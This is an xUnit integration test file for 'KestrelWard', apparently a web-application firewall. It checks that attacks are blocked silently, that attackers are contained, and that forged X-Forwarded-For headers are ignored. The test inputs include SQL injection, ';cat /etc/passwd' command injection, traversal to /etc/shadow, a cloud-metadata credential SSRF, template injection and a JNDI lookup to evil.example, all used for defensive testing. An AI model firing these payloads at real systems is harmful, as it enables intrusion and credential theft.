namespace KestrelWard.Core.Tests;

using System.Net;
using System.Net.Http.Headers;
using System.Text.Json;
using FluentAssertions;
using Microsoft.AspNetCore.Builder;
using Microsoft.AspNetCore.Hosting;
using Microsoft.AspNetCore.Http;
using Microsoft.AspNetCore.TestHost;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.Hosting;
using KestrelWard.Core.Configuration;
using KestrelWard.Core.Extensions;
using KestrelWard.Core.Telemetry;
using Xunit;

/// <summary>
/// Etapa 9: testes ponta-a-ponta (<see cref="TestServer"/>) do motor de resposta graduada em modo Enforce. O IP de
/// conexão é simulado por um middleware de teste (como faria o host real), e <c>X-Forwarded-For</c> NÃO é confiável,
/// para provar que o cabeçalho forjado não permite conter terceiros.
/// </summary>
public sealed class ActiveResponseIntegrationTests : IAsyncLifetime
{
    private const string TestRemoteIpHeader = "X-Test-Remote-Ip";
    private const string Attacker = "198.51.100.20";
    private const string Victim = "198.51.100.21";

    private readonly string _tempDir = Path.Combine(Path.GetTempPath(), "kw_response_" + Guid.NewGuid().ToString("N"));
    private IHost _host = null!;
    private HttpClient _client = null!;
    private int _backendHits;

    public Task InitializeAsync() => StartAsync(_ => { });

    public async Task DisposeAsync()
    {
        _client.Dispose();
        await _host.StopAsync();
        _host.Dispose();
        if (Directory.Exists(_tempDir))
        {
            Directory.Delete(_tempDir, recursive: true);
        }
    }

    [Fact]
    public async Task Enforce_Silent_BlocksAttackBeforeBackend_WithoutRevealingDefense()
    {
        var response = await SendAsync("/api/v1/orders?id=1%20UNION%20SELECT%20password%20FROM%20users--", Attacker);

        response.StatusCode.Should().Be(HttpStatusCode.NotFound, "resposta silenciosa: parece só um recurso inexistente");
        response.Headers.Should().NotContain(h => h.Key.StartsWith("X-KestrelWard", StringComparison.OrdinalIgnoreCase));
        (await response.Content.ReadAsStringAsync()).Should().BeEmpty();
        _backendHits.Should().Be(0, "o payload nunca chega ao backend");

        // Uma requisição limpa do mesmo IP (ainda não contido) segue normalmente.
        (await SendAsync("/api/v1/orders?page=2", Attacker)).StatusCode.Should().Be(HttpStatusCode.OK);
        _backendHits.Should().Be(1);

        var events = await ReadEventsAsync();
        var blocked = events.Single(e => e.GetProperty("class_uid").GetInt32() == 4002 && e.GetProperty("action").GetString() == "Blocked");
        blocked.GetProperty("response").GetProperty("action").GetString().Should().Be("block_request");
        blocked.GetProperty("response").GetProperty("enforced").GetBoolean().Should().BeTrue();
        blocked.GetProperty("response").GetProperty("silent").GetBoolean().Should().BeTrue();
        blocked.GetProperty("detection").GetProperty("cwes").EnumerateArray().Select(x => x.GetString()).Should().Contain("CWE-89");
    }

    [Fact]
    public async Task Campaign_ContainsAttacker_VictimKeepsAccess_AndForgedXffIsIgnored()
    {
        // O atacante forja X-Forwarded-For com o IP da vítima, tentando fazer o KestrelWard conter a vítima.
        var payloads = new[]
        {
            "/search?q=1%20UNION%20SELECT%20username,password%20FROM%20users--",
            "/run?cmd=;cat%20/etc/passwd",
            "/view?file=../../../../etc/shadow",
            "/api?u=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "/tpl?name={{7*7}}{{config.__class__.__init__.__globals__}}",
            "/x?q=${jndi:ldap://evil.example/a}",
        };

        foreach (var payload in payloads)
        {
            (await SendAsync(payload, Attacker, forgedXff: Victim)).StatusCode.Should().Be(HttpStatusCode.NotFound);
        }

        // Atacante contido: até uma requisição limpa é absorvida.
        (await SendAsync("/api/v1/orders", Attacker)).StatusCode.Should().Be(HttpStatusCode.NotFound);

        // A vítima (cujo IP foi forjado) continua com acesso normal.
        (await SendAsync("/api/v1/orders", Victim)).StatusCode.Should().Be(HttpStatusCode.OK);
        _backendHits.Should().Be(1, "só a requisição legítima da vítima chegou ao backend");

        var events = await ReadEventsAsync();
        events.Where(e => e.TryGetProperty("response", out _))
            .Select(e => e.GetProperty("src_endpoint").GetProperty("ip").GetString())
            .Should().OnlyContain(ip => ip == Attacker, "a identidade do ator é o IP de conexão, nunca o XFF forjado");

        var alerts = events.Where(e => e.GetProperty("class_uid").GetInt32() == 2004).ToList();
        alerts.Select(a => a.GetProperty("finding_info").GetProperty("rule_id").GetString())
            .Should().Contain("KW-RESPONSE-ACTOR-CONTAINED");
        alerts.Should().HaveCountLessThanOrEqualTo(3, "alertas deduplicados por nível, não um por requisição");
        alerts.Should().OnlyContain(a => a.GetProperty("category_uid").GetInt32() == 2);
    }

    [Fact]
    public async Task CanaryTrap_StillDeceives_UntilActorIsContained()
    {
        var lure = await SendAsync("/.env", Attacker, userAgent: "sqlmap/1.8");
        lure.StatusCode.Should().Be(HttpStatusCode.OK, "a isca vence o bloqueio: o atacante recebe a resposta falsa");

        await ContainAsync(Attacker);

        var lureAfter = await SendAsync("/.env", Attacker);
        lureAfter.StatusCode.Should().Be(HttpStatusCode.NotFound, "ator contido não recebe mais iscas");
    }

    [Fact]
    public async Task CanaryCredentialReuse_StillBlocksWith403_UnderEnforce()
    {
        var lure = await SendAsync("/api/v1/admin/debug-tokens", "198.51.100.30");
        using var doc = JsonDocument.Parse(await lure.Content.ReadAsStringAsync());
        var token = doc.RootElement.GetProperty("access_token").GetString();

        var reuse = new HttpRequestMessage(HttpMethod.Get, "/api/v1/orders");
        reuse.Headers.Add(TestRemoteIpHeader, "198.51.100.30");
        reuse.Headers.Authorization = new AuthenticationHeaderValue("Bearer", token);
        (await _client.SendAsync(reuse)).StatusCode.Should().Be(HttpStatusCode.Forbidden);
    }

    [Fact]
    public async Task ContainedActorFlood_IsAggregated_NotOneEventPerRequest()
    {
        await ContainAsync(Attacker);
        for (var i = 0; i < 100; i++)
        {
            await SendAsync("/api/v1/orders", Attacker);
        }

        var events = await ReadEventsAsync();
        events.Count(e => e.TryGetProperty("response", out var r) && r.GetProperty("action").GetString() == "contained")
            .Should().BeLessThanOrEqualTo(1, "100 requisições de um ator contido viram no máximo 1 evento por minuto");
    }

    [Fact]
    public async Task NonSilentForbiddenStyle_IsExplicit()
    {
        await RestartAsync(o =>
        {
            o.Response.Silent = false;
            o.Response.BlockStyle = ActiveResponseBlockStyle.Forbidden;
        });

        var response = await SendAsync("/run?cmd=;cat%20/etc/passwd", Attacker);
        response.StatusCode.Should().Be(HttpStatusCode.Forbidden);
        response.Headers.GetValues("X-KestrelWard-Action").Should().Contain("Blocked");
    }

    [Fact]
    public async Task DeceiveStyle_ReturnsPlausibleEmptySuccess()
    {
        await RestartAsync(o => o.Response.BlockStyle = ActiveResponseBlockStyle.Deceive);

        var response = await SendAsync("/search?q=1%20UNION%20SELECT%20username,password%20FROM%20users--", Attacker);
        response.StatusCode.Should().Be(HttpStatusCode.OK);
        (await response.Content.ReadAsStringAsync()).Should().Be("{}");
        _backendHits.Should().Be(0);
    }

    [Fact]
    public async Task MonitorMode_NeverChangesTheResponse()
    {
        await RestartAsync(o => o.Response.Mode = ActiveResponseMode.Monitor);

        for (var i = 0; i < 6; i++)
        {
            (await SendAsync("/run?cmd=;cat%20/etc/passwd", Attacker)).StatusCode.Should().Be(HttpStatusCode.OK);
        }

        _backendHits.Should().Be(6);
        var events = await ReadEventsAsync();
        events.Where(e => e.GetProperty("class_uid").GetInt32() == 4002)
            .Should().OnlyContain(e => e.GetProperty("action").GetString() == "WouldBlock");
        var decisions = events.Where(e => e.TryGetProperty("response", out _)).Select(e => e.GetProperty("response")).ToList();
        decisions.Should().Contain(r => r.GetProperty("action").GetString() == "contain_actor" && !r.GetProperty("enforced").GetBoolean());
    }

    [Fact]
    public async Task BenignTraffic_InEnforce_ReachesBackendUntouched()
    {
        var benign = new[]
        {
            "/api/v1/orders?customer=O%27Brien&page=1",
            "/api/v1/orders?q=select%20a%20product&sort=desc",
            "/api/v1/orders?filter=price%20gt%2010%20and%20stock%20eq%20true",
            "/api/v1/orders?redirect_uri=%2Fdashboard&state=abc123",
        };

        foreach (var url in benign)
        {
            (await SendAsync(url, Attacker)).StatusCode.Should().Be(HttpStatusCode.OK, url);
        }

        _backendHits.Should().Be(benign.Length);
    }

    private async Task ContainAsync(string ip)
    {
        for (var i = 0; i < 3; i++)
        {
            await SendAsync("/run?cmd=;cat%20/etc/passwd", ip);
        }
    }

    private async Task<HttpResponseMessage> SendAsync(string url, string remoteIp, string? forgedXff = null, string? userAgent = null)
    {
        var request = new HttpRequestMessage(HttpMethod.Get, url);
        request.Headers.Add(TestRemoteIpHeader, remoteIp);
        if (forgedXff is not null)
        {
            request.Headers.Add("X-Forwarded-For", forgedXff);
        }

        if (userAgent is not null)
        {
            request.Headers.UserAgent.ParseAdd(userAgent);
        }

        return await _client.SendAsync(request);
    }

    private async Task<List<JsonElement>> ReadEventsAsync()
    {
        await _host.Services.GetRequiredService<IOcsfSecurityLogger>().FlushAsync();
        var path = Path.Combine(_tempDir, "ocsf.jsonl");
        return File.Exists(path)
            ? (await File.ReadAllLinesAsync(path)).Select(l => JsonDocument.Parse(l).RootElement).ToList()
            : new List<JsonElement>();
    }

    private async Task RestartAsync(Action<KestrelWardOptions> configure)
    {
        await DisposeAsync();
        _backendHits = 0;
        await StartAsync(configure);
    }

    private async Task StartAsync(Action<KestrelWardOptions> configure)
    {
        Directory.CreateDirectory(_tempDir);
        var rulesPath = LocateRulesYaml();

        _host = await new HostBuilder()
            .ConfigureWebHost(web =>
            {
                web.UseTestServer();
                web.ConfigureServices(services =>
                {
                    services.AddRouting();
                    services.AddKestrelWard(o =>
                    {
                        o.RulesFilePath = rulesPath;
                        o.OcsfLogFilePath = Path.Combine(_tempDir, "ocsf.jsonl");
                        o.TrustForwardedForHeader = false;
                        o.Response.Mode = ActiveResponseMode.Enforce;
                        configure(o);
                    });
                });
                web.Configure(app =>
                {
                    // Simula o IP de conexão resolvido pelo host (no TestServer ele é nulo).
                    app.Use(async (ctx, next) =>
                    {
                        if (ctx.Request.Headers.TryGetValue(TestRemoteIpHeader, out var ip))
                        {
                            ctx.Connection.RemoteIpAddress = IPAddress.Parse(ip.ToString());
                        }

                        await next();
                    });
                    app.UseKestrelWard();
                    app.UseRouting();
                    app.UseEndpoints(e =>
                    {
                        RequestDelegate backend = async ctx =>
                        {
                            Interlocked.Increment(ref _backendHits);
                            ctx.Response.ContentType = "application/json";
                            await ctx.Response.WriteAsync("{\"ok\":true}");
                        };
                        e.MapGet("/api/v1/orders", backend);
                        e.MapGet("/run", backend);
                        e.MapGet("/search", backend);
                    });
                });
            })
            .StartAsync();

        _client = _host.GetTestClient();
    }

    private static string LocateRulesYaml()
    {
        var dir = new DirectoryInfo(AppContext.BaseDirectory);
        while (dir is not null)
        {
            var candidate = Path.Combine(dir.FullName, "rules", "attack-patterns", "default-canary-rules.yaml");
            if (File.Exists(candidate))
            {
                return candidate;
            }

            dir = dir.Parent;
        }

        throw new FileNotFoundException("default-canary-rules.yaml não encontrado.");
    }
}
